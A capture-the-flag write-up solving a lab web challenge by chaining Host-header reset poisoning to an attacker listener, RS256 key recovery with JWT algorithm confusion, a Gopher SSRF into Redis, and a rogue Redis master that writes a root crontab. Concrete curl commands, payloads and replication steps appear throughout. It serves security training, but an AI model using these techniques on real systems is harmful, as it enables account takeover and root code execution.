# The Last Edit

| | |
|---|---|
| Event | HackerLab 2026, qualifiers |
| Category | web |
| Points | 500 (40 solves) |
| Flag | `HLB2026{...}` |

> Chaque journal possède un endroit où les histoires finissent lorsqu'elles ne méritent plus de vivre. Le *Tervalis Herald* en possède un aussi, mais certaines histoires y sont étrangement difficiles à enterrer. Le dossier Varga semble avoir développé une seconde vie, comme si quelqu'un, quelque part, refusait de laisser mourir cette version des faits.

The *Tervalis Herald* is about to broadcast the "Varga file". In newsroom terms, we have to **spike** it: mark it as killed so it never runs. The description already hints that this won't be enough, and it wasn't. Something keeps bringing the story back.

## Step 1: a journalist account, through the reset email

Earlier in the mission we had found a journalist's address, `sherlock4821@herald.trv`. The site has a password reset form, `POST /newsroom/reset`.

The reset link in the email is built from the request's **`Host` header**. And an automated mail agent, `HeraldMailAgent`, actually opens the links in those emails. So if we send the reset request with our own address as `Host`, the link points to us, and the bot delivers the token to our server:

```bash
python3 listener.py      # small HTTP server that logs every request

curl -H "Host: <our VPN IP>:8000" \
  --data-urlencode "email=sherlock4821@herald.trv" \
  http://<instance>:8080/newsroom/reset
```

A few seconds later the listener logs a `GET` with `token=...` in the URL. We set a new password with it on `/newsroom/reset/confirm` and log in as the journalist.

## Step 2: from journalist to editor, without the private key

Logging in sets a `herald_session` cookie: a JWT signed with RS256 that carries the journalist's role. The newsroom admin needs `role: editor`.

Like in [Great Sage Equal to Heaven](../great-sage-equal-to-heaven/), the server also accepts HS256 tokens and uses the RSA public key as the HMAC secret. The difference: this time no endpoint gives us the public key. We had to **rebuild it from two signatures**.

An RS256 signature `s` on a message works like this: `s^e mod n = m`, where `m` is the padded hash of the message, `e` is the public exponent (almost always 65537), and `n` is the modulus we want. So `s^e - m` is a multiple of `n`. With two tokens signed by the same key:

```text
gcd(s1^e - m1, s2^e - m2) = k × n      (k is small)
```

We logged in twice to get two different tokens (different `iat` and `jti`). For each one, `recover_n.py`:

1. takes the signing input, `base64url(header).base64url(payload)`;
2. decodes the signature into a big integer `s`;
3. rebuilds `m` the way PKCS#1 v1.5 does: `00 01 FF…FF 00`, then the SHA-256 `DigestInfo` prefix `3031300d060960864801650304020105000420`, then the hash;
4. computes the GCD with `gmpy2`, which handles these very large integers, removes the small leftover factors, and checks that `s1^e mod n == m1`.

Then `forge_editor.py` turns `n` and `e` back into the exact PEM file the server uses: a PKCS#1 `(n, e)` sequence, wrapped in a SubjectPublicKeyInfo with the `rsaEncryption` OID, base64 in 64-character lines. It has to match byte for byte, because those bytes are the HMAC secret. We signed a token with `"alg": "HS256"` and `"role": "editor"`, and `/newsroom/admin` answered `200`.

## Step 3: an SSRF to Redis

The admin area has a preview form, `POST /newsroom/admin/preview`, that fetches whatever is in its `file` parameter, and it accepts the **Gopher** scheme. Redis listens on `127.0.0.1:6379`. Gopher lets us send raw bytes to a TCP port, so we can speak the Redis protocol through it:

```text
gopher://127.0.0.1:6379/_PING%0D%0AQUIT%0D%0A
```

The `%0D%0A` sequences become the CRLFs Redis expects between commands. The tricky part is that the whole URL is itself sent as a form field, so it gets encoded twice: once for Gopher, once for the form. Our helper `redis_ssrf.sh` does both and extracts the Redis answer from the `<pre>` block of the preview page.

Redis held two keys: `herald:dossier:state` and `herald:deadline`.

## Step 4: spiking the file isn't enough

As an editor, we could set the file's state to `spiked`, and also write directly to Redis. We tried every variation:

- setting `spiked` over and over, several times per second;
- writing `herald:dossier:state=spiked` straight into Redis;
- pushing `herald:deadline` far into the future, or deleting it;
- removing write permissions from Redis' `default` user, so nothing could change the state back.

Each time, the page looked right, and each time, at broadcast time, the site announced that a **continuity service** had restored the story. The state in Redis was only what users see. Something else did the restoring.

Reading the app's behaviour (and later its code), we found two copies of everything:

- the state exists in Redis **and** in Flask's memory (`_MEM_STATE`), which is why the page could show `spiked` even when Redis refused our writes;
- the deadline exists in Redis (`herald:deadline`, used by the continuity script) **and** in Flask's memory (`EMBARGO_UNTIL`, fixed at boot, used to decide the outcome).

The continuity service turned out to be a **cron job** that restores the file from a snapshot at broadcast time. To win, we had to disarm it on the system, not in Redis.

## Step 5: looking around the machine through Redis

Redis can't run commands, but `CONFIG SET dir` changes its working directory, and it succeeds or fails depending on whether the directory exists. That's enough to probe the filesystem. `/proc/<pid>/cwd` is a symlink to a process's working directory, so pointing Redis at it and reading `CONFIG GET dir` back tells us where each process runs:

```text
PID 1   cwd=/app                       python /app/app.py
PID 9   cwd=/app                       redis, running as root
PID 20  cwd=/var/spool/cron/crontabs   busybox-crond
```

Redis runs as root, in the same container as `busybox-crond`. If we can make Redis write a file in `/var/spool/cron/crontabs/`, we get commands run as root.

## Step 6: writing an exact file with Redis

The classic trick is `CONFIG SET dir`, `CONFIG SET dbfilename`, then `SAVE`. It writes a file where we want, but the file is a Redis database dump: binary header, metadata, our data somewhere in the middle. Cron rejected it.

The cleaner trick is **replication**. When Redis becomes a replica, it downloads the master's database and saves the bytes it receives to `dir/dbfilename`, exactly as sent. So we became the master. `cron_recon_replica.py` runs a fake Redis master on port 6381 that answers the handshake and then sends our crontab as the "database":

```text
Redis       -> fake master : PING
fake master -> Redis       : +PONG
Redis       -> fake master : REPLCONF ...
fake master -> Redis       : +OK
Redis       -> fake master : PSYNC ? -1
fake master -> Redis       : +FULLRESYNC 0000000000000000000000000000000000000000 1
fake master -> Redis       : $<length>\r\n<our crontab, byte for byte>
```

Through the SSRF, we created a temporary Redis user with full rights (so earlier experiments with the `default` user's permissions couldn't get in the way), then:

```text
CONFIG SET dir /var/spool/cron/crontabs
CONFIG SET dbfilename root
REPLICAOF <our VPN IP> 6381
```

Redis connects out to us, receives the crontab, and writes it as `/var/spool/cron/crontabs/root`. The script then puts everything back: `REPLICAOF NO ONE`, `dir` back to `/app`, `dbfilename` back to `dump.rdb`, and the temporary user deleted.

Two wrong targets before this one: `/etc/crontab` received the exact bytes, but this BusyBox `crond` only reads the per-user spool. And since it's a user crontab, the line must not have a `root` field after the schedule.

## Step 7: disarming the continuity service

With root access, we could read `/app/app.py`. The win condition is roughly:

```python
BACKUP_PATH  = "/srv/backup/dossier-varga.json"
CRONTAB_PATH = "/var/spool/cron/crontabs/root"

def prevented():
    return dossier_state() == "spiked" and backend_neutralized()
```

`backend_neutralized()` wants the snapshot gone **and** a readable root crontab that no longer mentions `continuity.sh`. Deleting the crontab isn't enough: the check opens the file. And after the deadline, if the file isn't `spiked`, `_reseed()` restores both the snapshot and the original crontab.

So the final crontab runs once as root and:

1. deletes `/srv/backup/dossier-varga.json`;
2. overwrites the root crontab with a single harmless line, `SHELL=/bin/sh`;
3. sets it to mode `0600`;
4. writes a report to `/app/static/` so we can check the result over HTTP.

```text
snapshot=absent
cron=neutralized
```

A first version wrote `# continuity disabled` instead of `SHELL=/bin/sh`. The `#` inside the cron command broke how BusyBox parsed the line, and the job didn't run properly.

One last ordering detail: our fake "database" isn't a valid Redis dump, so Redis may wipe its keys during the resync. Setting the state must come **last**:

```bash
curl -H "Cookie: herald_session=$EDITOR_TOKEN" \
  -H 'Content-Type: application/json' \
  --data '{"state":"spiked"}' \
  http://<instance>:8080/newsroom/articles/dossier-varga/state
```

The homepage now reads *diffusion empêchée*: the snapshot is gone, cron can no longer run `continuity.sh`, and the file stays spiked.

## What didn't work

- **Keeping the state at `spiked`**, by any means: the visible state was never what decided the outcome.
- **Moving `herald:deadline`**: the deadline that matters lives in Flask's memory.
- **Redis ACLs**: they block writes, but the win check doesn't look at them. And they persist, so they had to be restored after each test.
- **Looking for hidden keys** like `continuity`, `armed` or `snapshot`: the continuity service is a file and a cron job, not Redis data.
- **Loading a Redis module**: we could write one through replication, but `MODULE LOAD` was disabled.
- **Crashing Redis** (Slowloris, HyperLogLog corruption): neither reliable nor needed once cron gave us root.

## The chain in short

1. **Host header poisoning**: the reset token comes to our server.
2. **RSA key recovery**: two RS256 signatures give the public key's modulus.
3. **JWT algorithm confusion**: an HS256 token signed with that key makes us editor.
4. **SSRF with Gopher**: raw commands to the local Redis.
5. **Filesystem probing** with `CONFIG SET dir`: Redis runs as root next to `crond`.
6. **Rogue Redis master**: replication writes our exact crontab into the spool.
7. **Neutralisation**: snapshot deleted, cron disarmed, and the file spiked last.
